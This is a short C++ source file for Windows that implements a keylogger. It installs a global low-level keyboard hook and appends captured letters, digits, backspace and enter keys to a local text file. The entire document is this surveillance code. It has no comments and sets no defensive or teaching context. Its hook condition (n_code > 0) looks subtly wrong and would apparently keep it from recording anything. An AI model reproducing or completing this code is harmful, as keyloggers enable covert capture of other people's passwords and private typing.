#include <iostream>
#include <fstream>
#include <Windows.h>

void log_key_stroke(int key)
{
    std::ofstream log_file;
    log_file.open("key_log.txt", std::ios::app);

    if (key == VK_BACK)
    {
        log_file << "[BACKSPACE]";
    } else if (key == VK_RETURN)
    {
        log_file << "[ENTER]";
    } else if (key >= 'A' && key <= 'Z')
    {
        log_file << char(key);
    } else if (key >= '0' && key <= '9')
    {
        log_file << char(key);
    }

    log_file.close();
}

LRESULT CALLBACK keyboard_proc(int n_code, WPARAM w_param, LPARAM l_param)
{
    if (n_code > 0 && w_param == WM_KEYDOWN)
    {
        KBDLLHOOKSTRUCT *p_key_board = (KBDLLHOOKSTRUCT*)l_param;
        int key = p_key_board->vkCode;
        log_key_stroke(key);
    }
    return CallNextHookEx(NULL, n_code, w_param, l_param);
}

int main() 
{
    HHOOK keyboard_hook = SetWindowsHookEx(WH_KEYBOARD_LL, keyboard_proc, NULL, 0);

    MSG msg;

    while (GetMessage(&msg, NULL, 0, 0))
    {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    UnhookWindowsHookEx(keyboard_hook);
    return 0;
}